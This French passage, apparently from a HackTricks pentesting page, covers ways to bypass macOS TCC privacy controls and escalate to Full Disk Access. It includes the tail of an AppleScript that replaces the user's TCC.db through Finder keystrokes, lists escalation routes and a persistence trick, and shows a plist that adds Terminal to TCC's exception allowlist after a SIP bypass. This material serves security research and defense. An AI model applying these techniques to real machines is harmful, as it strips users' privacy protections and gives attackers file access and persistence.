    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` vers FDA\*

Consultez cette page pour découvrir des [**payloads permettant d’exploiter les autorisations d’accessibilité**](macos-tcc-payloads.md#accessibility) afin d’obtenir une élévation de privilèges vers FDA\* ou d’exécuter un keylogger, par exemple.

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Client Endpoint Security vers FDA**

Si vous avez **`kTCCServiceEndpointSecurityClient`**, vous avez FDA. Point final.

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>Fichier System Policy SysAdmin vers FDA

**`kTCCServiceSystemPolicySysAdminFiles`** permet de **modifier** l’attribut **`NFSHomeDirectory`** d’un utilisateur, ce qui change son dossier personnel et permet donc de **contourner TCC**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>Base de données TCC de l’utilisateur vers FDA

Même si vous obtenez des **autorisations d’écriture** sur la base de données **TCC de l’utilisateur**, vous **ne pouvez pas** vous accorder les autorisations **`FDA`** : seule la base de données système peut les accorder.

Mais vous **pouvez** vous accorder **`Automation rights to Finder`** et exploiter la technique précédente pour obtenir une élévation de privilèges vers FDA\*.

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**De FDA aux autorisations TCC**

Le nom TCC de **Full Disk Access** est **`kTCCServiceSystemPolicyAllFiles`**

Je ne pense pas qu’il s’agisse d’une véritable élévation de privilèges, mais au cas où cela vous serait utile : si vous contrôlez un programme disposant de FDA, vous pouvez **modifier la base de données TCC des utilisateurs et vous accorder n’importe quel accès**. Cela peut servir de technique de persistance si vous risquez de perdre vos autorisations FDA.

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**Du contournement de SIP au contournement de TCC**

La **base de données TCC** du système est protégée par **SIP** ; c’est pourquoi seuls les processus disposant des **entitlements indiqués pourront la modifier**. Par conséquent, si un attaquant trouve un moyen de **contourner SIP** pour un **fichier** (c’est-à-dire de pouvoir modifier un fichier soumis aux restrictions de SIP), il pourra :

- **Supprimer la protection** d’une base de données TCC et s’accorder toutes les autorisations TCC. Il pourrait, par exemple, exploiter l’un des fichiers suivants :
  - La base de données TCC du système
  - REG.db
  - MDMOverrides.plist

Il existe toutefois une autre façon d’exploiter ce **contournement de SIP pour contourner TCC** : le fichier `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` est une liste d’autorisation des applications qui nécessitent une exception TCC. Par conséquent, si un attaquant peut **supprimer la protection SIP** de ce fichier et y ajouter sa **propre application**, celle-ci pourra contourner TCC.\
Par exemple, pour ajouter Terminal :

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>Contournements de TCC


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Analyse approfondie de TCC.db sur macOS - Blog de Rainforest QA](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - script de suivi de com.apple.macl (Gist de brunerd)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [Suivre et traiter com.apple.macl](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [Contourner les protections de la vie privée des utilisateurs assurées par TCC sur macOS, par accident et par conception](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Modifier le répertoire personnel et contourner TCC, alias CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [Injection SQL dans TCC : et pourquoi elle ne représentait (probablement) pas un risque de sécurité (cette fois)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [Emplacement et acquisition de TCC.db sur macOS](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [Configurer l’App Sandbox de macOS](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Autorisation d’accès à la caméra](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Paramètres du profil de gestion des appareils « Privacy Preferences Policy Control » pour les appareils Apple](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Analyse d’une intrusion sur macOS, du leurre à la compromission](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
